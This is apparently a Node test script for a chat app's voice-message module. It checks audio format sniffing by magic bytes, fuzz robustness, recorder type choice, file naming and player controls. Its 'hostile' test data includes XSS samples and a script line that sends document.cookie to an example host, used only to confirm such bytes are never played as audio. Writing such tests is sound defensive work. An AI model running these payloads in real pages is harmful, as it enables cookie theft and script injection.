#!/usr/bin/env node
// SPDX-License-Identifier: MIT
// Copyright (c) 2026 The Bento authors
// bento/talk's voice messages, the parts that need no browser:
//
//   node scripts/test-talk-voice.ts
//
//   SNIFF     what is played is decided from the first bytes (audioType in
//             talk/src/audio.ts): each audio magic is accepted (a recorder's
//             own webm header, OGG, an M4A/M4B brand major or compatible,
//             a generic MP4 whose every track is sound (a browser's audio/mp4
//             recording), ID3 and a bare layer III frame, WAV), and everything else is
//             not, whatever it is named: HTML, SVG and script bytes, a webm
//             whose header says another DocType (or says "webm" only outside
//             its header), an MP4 with a video track or no movie box, an image (a WEBP is
//             a RIFF too), AAC and JPEG sync bytes, short and truncated
//             headers. 3,000 seeded random buffers never throw, and none
//             without a magic is called audio.
//   RECORDER  the type asked of MediaRecorder, in order, and a browser whose
//             isTypeSupported throws; the file name a recording is sent as
//             (the same in every interface language, safe on every disk).
//   PLAYER    the clock text (unknown duration included), the speed cycle,
//             and the level meter's range.
//
// MUTANT (applied by hand, 2026-12-21, judged by exit code): in
// talk/src/audio.ts audioType, return 'audio/webm' for any EBML header
// (drop the DocType check) → "an EBML header whose DocType is matroska is
// not played" and "…'webm' only after the header…" go red. A second: accept
// every `ftyp` → "a generic isom/mp42 MP4 with no movie box…" and "one with a
// video track…" go red.

import { audioType, clock, levelOf, nextRate, voiceFileName, voiceType, MAX_VOICE_MS, VOICE_TYPES } from '../talk/src/audio.ts'
import { safeFileName, MAX_FILE_BYTES } from '../talk/src/model.ts'

let failures = 0
let checks = 0
function ok(cond: boolean, msg: string) {
  checks++
  if (!cond) { failures++; console.log(`  FAIL  ${msg}`) }
  else console.log(`  ok    ${msg}`)
}

const bytes = (...parts: Array<string | number[]>): Uint8Array => {
  const out: number[] = []
  for (const p of parts) {
    if (typeof p === 'string') for (const c of p) out.push(c.charCodeAt(0) & 0xff)
    else out.push(...p)
  }
  while (out.length < 64) out.push(0)
  return new Uint8Array(out)
}
const text = (s: string): Uint8Array => new TextEncoder().encode(s)

console.log('bento/talk — voice messages\n')

console.log('SNIFF')
// The EBML header Chrome's MediaRecorder writes for audio/webm;codecs=opus.
const WEBM = bytes([0x1a, 0x45, 0xdf, 0xa3, 0x9f, 0x42, 0x86, 0x81, 0x01, 0x42, 0xf7, 0x81, 0x01, 0x42, 0xf2, 0x81, 0x04, 0x42, 0xf3, 0x81, 0x08,
  0x42, 0x82, 0x84], 'webm', [0x42, 0x87, 0x81, 0x04, 0x42, 0x85, 0x81, 0x02, 0x18, 0x53, 0x80, 0x67, 0x01, 0xff, 0xff, 0xff, 0xff, 0xff, 0xff, 0xff])
ok(audioType(WEBM) === 'audio/webm', 'a recorder\'s webm header (EBML, DocType webm) is audio/webm')
const header = (doctype: string): Uint8Array => bytes([0x1a, 0x45, 0xdf, 0xa3, 0x80 | (4 + 3 + doctype.length), 0x42, 0x86, 0x81, 0x01, 0x42, 0x82, 0x80 | doctype.length], doctype)
ok(audioType(header('webm')) === 'audio/webm', 'a minimal EBML header that says webm is too')
ok(audioType(header('matroska')) === null, 'an EBML header whose DocType is matroska is not played')
ok(audioType(bytes([0x1a, 0x45, 0xdf, 0xa3, 0x84, 0x42, 0x86, 0x81, 0x01, 0x42, 0x82, 0x84], 'mkvx', 'webm')) === null,
  'an EBML header that says "webm" only after the header (as data) is not played')
ok(audioType(bytes([0x1a, 0x45, 0xdf, 0xa3, 0x01, 0xff, 0xff, 0xff, 0xff, 0xff, 0xff, 0xff])) === null, 'an EBML header of unknown size with no DocType is not played, and does not throw')
ok(audioType(bytes([0x1a, 0x45, 0xdf, 0xa3, 0x00])) === null, 'nor does a broken size')
ok(audioType(new Uint8Array([0x1a, 0x45, 0xdf, 0xa3, 0x9f, 0x42, 0x86, 0x81, 0x01, 0x42, 0x82, 0x84, 0x77, 0x65])) === null, 'nor a header cut short inside its DocType')
ok(audioType(bytes('OggS', [0, 2])) === 'audio/ogg', 'OggS is audio/ogg')
const ftyp = (major: string, ...compat: string[]): Uint8Array => {
  const size = 16 + compat.length * 4
  return bytes([0, 0, 0, size], 'ftyp', major, [0, 0, 0, 0], ...compat)
}
ok(audioType(ftyp('M4A ', 'M4A ', 'mp42', 'isom')) === 'audio/mp4', 'an MP4 whose major brand is M4A is audio/mp4')
ok(audioType(ftyp('M4B ')) === 'audio/mp4', 'so is an M4B audiobook')
ok(audioType(ftyp('mp42', 'isom', 'M4A ')) === 'audio/mp4', 'and one that lists M4A among its compatible brands')
ok(audioType(ftyp('isom', 'isom', 'iso2', 'mp41')) === null && audioType(ftyp('mp42', 'mp42', 'isom')) === null, 'a generic isom/mp42 MP4 with no movie box is not played (it may be video: a download)')
// a generic MP4 is audio when its movie's every track is sound: what Chromium's
// MediaRecorder writes for audio/mp4 (brand isom, iso6, iso2, mp41)
const box = (type: string, ...body: number[][]): number[] => {
  const inner = body.flat()
  const n = inner.length + 8
  return [n >>> 24, (n >>> 16) & 255, (n >>> 8) & 255, n & 255, ...[...type].map((c) => c.charCodeAt(0)), ...inner]
}
const hdlr = (kind: string): number[] => box('hdlr', [0, 0, 0, 0, 0, 0, 0, 0, ...[...kind].map((c) => c.charCodeAt(0)), 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0])
const trak = (kind: string): number[] => box('trak', box('tkhd', new Array(12).fill(0)), box('mdia', box('mdhd', new Array(12).fill(0)), hdlr(kind)))
const mp4 = (...moov: number[][]): Uint8Array => new Uint8Array([...box('ftyp', [...'isom'].map((c) => c.charCodeAt(0)), [0, 0, 2, 0], [...'isomiso6iso2mp41'].map((c) => c.charCodeAt(0))), ...box('moov', box('mvhd', new Array(12).fill(0)), ...moov)])
ok(audioType(mp4(trak('soun'))) === 'audio/mp4', 'a generic MP4 whose one track is sound is audio/mp4 (a browser\'s audio/mp4 recording)')
ok(audioType(mp4(trak('soun'), trak('soun'))) === 'audio/mp4', 'so is one with two sound tracks')
ok(audioType(mp4(trak('vide'))) === null && audioType(mp4(trak('soun'), trak('vide'))) === null, 'one with a video track is not played, also beside a sound track')
ok(audioType(mp4()) === null, 'nor one whose movie has no track')
const cut = mp4(trak('soun'))
ok(audioType(cut.subarray(0, cut.length - 20)) === null, 'nor one whose movie box is cut short')
ok(audioType(mp4(box('trak', box('mdia', box('hdlr', [0, 0]))))) === null, 'nor one whose handler box is too short to say')
ok(audioType(ftyp('qt  ')) === null && audioType(ftyp('3gp4')) === null, 'nor a QuickTime or 3GP file')
ok(audioType(bytes([0, 0, 0x10, 0], 'ftyp', 'isom', [0, 0, 0, 0], 'M4A ')) === null, 'nor an ftyp box whose size is absurd')
ok(audioType(bytes('ID3', [4, 0, 0])) === 'audio/mpeg' && audioType(bytes('ID3', [3, 0, 0])) === 'audio/mpeg', 'an ID3v2.3/2.4 tag is audio/mpeg')
ok(audioType(bytes('ID3', [0xff, 0, 0])) === null, 'an ID3 tag of an unknown version is not')
ok(audioType(bytes([0xff, 0xfb, 0x90, 0x64])) === 'audio/mpeg', 'an MPEG-1 layer III frame header is audio/mpeg')
ok(audioType(bytes([0xff, 0xf3, 0x48, 0xc4])) === 'audio/mpeg', 'and an MPEG-2 one')
ok(audioType(bytes([0xff, 0xf1, 0x50, 0x80])) === null, 'an AAC (ADTS) sync is not taken for layer III')
ok(audioType(bytes([0xff, 0xd8, 0xff, 0xe0])) === null, 'nor is a JPEG')
ok(audioType(bytes([0xff, 0xfb, 0xf0, 0x64])) === null && audioType(bytes([0xff, 0xfb, 0x9c, 0x64])) === null, 'nor a frame with a bad bitrate or a reserved sample rate')
ok(audioType(bytes([0xff, 0xeb, 0x90, 0x64])) === null, 'nor one whose version is the reserved one')
ok(audioType(bytes('RIFF', [0x24, 0, 0, 0], 'WAVEfmt ')) === 'audio/wav', 'RIFF…WAVE is audio/wav')
ok(audioType(bytes('RIFF', [0x24, 0, 0, 0], 'WEBPVP8 ')) === null, 'RIFF…WEBP is an image, not audio')
ok(audioType(bytes([0x89], 'PNG\r\n\x1a\n')) === null, 'a PNG is not audio')

// a hostile file is what its bytes are, whatever it is called (the name never reaches audioType)
const hostile: Array<[string, Uint8Array]> = [
  ['HTML', text('<!doctype html><html><body><script>parent.pwned=1</script></body></html>')],
  ['SVG', text('<svg xmlns="http://www.w3.org/2000/svg" onload="alert(1)"><script>alert(2)</script></svg>')],
  ['script', text('window.pwned = 1; fetch("https://example.com/" + document.cookie)')],
  ['HTML after a BOM', new Uint8Array([0xef, 0xbb, 0xbf, ...text('<html><script>alert(1)</script></html>')])],
  ['"OggS" not at the start', text('<html>OggS<script>alert(1)</script></html>')],
  ['"webm" in text', text('<html>\x1aE\xdf\xa3 webm</html>')],
  ['a bento document', text('<!doctype html><script type="application/bento+json" id="bento-doc">{"format":"bento/talk"}</script>')],
]
for (const [what, b] of hostile) ok(audioType(b) === null, `${what} bytes named "voice.webm" are not played`)
ok(audioType(text('OggS')) === null && audioType(new Uint8Array(0)) === null && audioType(new Uint8Array([0x1a, 0x45, 0xdf, 0xa3])) === null,
  'nothing shorter than 12 bytes is audio')

// seeded fuzz: never throws; nothing without a magic at 0 or 4 is audio
let seed = 0x5eed
const rnd = (): number => { seed = (seed * 1103515245 + 12345) >>> 0; return seed >>> 8 }
let threw = 0, wrong = 0
const MAGIC = [[0x1a, 0x45, 0xdf, 0xa3], [...'OggS'].map((c) => c.charCodeAt(0)), [...'ID3'].map((c) => c.charCodeAt(0)), [...'RIFF'].map((c) => c.charCodeAt(0))]
for (let n = 0; n < 3000; n++) {
  const len = rnd() % 96
  const b = new Uint8Array(len)
  for (let i = 0; i < len; i++) b[i] = rnd() & 0xff
  // a third of them get a real magic, so the walkers behind each run on garbage
  if (n % 3 === 0 && len >= 4) b.set(MAGIC[n % MAGIC.length].slice(0, Math.min(4, len)))
  let r: string | null = null
  try { r = audioType(b) } catch { threw++ }
  const magic = MAGIC.some((m) => m.every((v, i) => b[i] === v)) || (b[0] === 0xff && (b[1] & 0xe0) === 0xe0) || String.fromCharCode(...b.subarray(4, 8)) === 'ftyp'
  if (r && !magic) wrong++
}
ok(threw === 0 && wrong === 0, `3,000 seeded random buffers: none throws, none without a magic is audio (threw ${threw}, wrong ${wrong})`)

console.log('\nRECORDER')
ok(voiceType(() => true) === 'audio/webm;codecs=opus', 'webm/opus is asked for first')
ok(voiceType((x) => x === 'audio/mp4') === 'audio/mp4', 'mp4 when that is all a browser records')
ok(voiceType(() => false) === null, 'none when it records none of them')
ok(voiceType((x) => { if (x.includes('opus')) throw new Error('no'); return x === 'audio/webm' }) === 'audio/webm', 'a browser whose isTypeSupported throws is taken as saying no')
ok(VOICE_TYPES.every((x) => x.startsWith('audio/')), 'every type asked for is audio')
const when = new Date(2026, 11, 21, 9, 5, 7)
const name = voiceFileName('audio/webm;codecs=opus', when)
ok(name === 'Voice message 2026-12-21 09.05.07.webm', `a recording is sent as "${name}"`)
ok(voiceFileName('audio/mp4', when).endsWith('.m4a'), 'an mp4 recording is named .m4a')
ok(safeFileName(name) === name, 'and the name is already safe to save under (no colon, no slash)')
ok(MAX_VOICE_MS === 300_000 && 32_000 / 8 * MAX_VOICE_MS / 1000 < MAX_FILE_BYTES / 4, 'five minutes at the bitrate asked for is far inside the file limit')

console.log('\nPLAYER')
ok(clock(0) === '0:00' && clock(1.9) === '0:01' && clock(65) === '1:05' && clock(3725) === '1:02:05', 'the clock reads m:ss and h:mm:ss')
ok(clock(Infinity) === '–:––' && clock(NaN) === '–:––' && clock(-1) === '–:––', 'an unknown length reads –:––')
ok(nextRate(1) === 1.5 && nextRate(1.5) === 2 && nextRate(2) === 1 && nextRate(0.7) === 1, 'the speed goes 1× → 1.5× → 2× → 1×, and anything else back to 1×')
ok(levelOf(new Uint8Array(256).fill(128)) === 0 && levelOf(new Uint8Array(0)) === 0, 'silence reads 0 on the meter')
const loud = new Uint8Array(256).map((_, i) => (i % 2 ? 255 : 0))
ok(levelOf(loud) === 1 && levelOf(new Uint8Array(256).map((_, i) => 128 + (i % 2 ? 10 : -10))) > 0, 'a full-scale signal reads 1, a quiet one more than 0')

console.log(`\n${checks - failures}/${checks} checks passed`)
if (failures) process.exit(1)
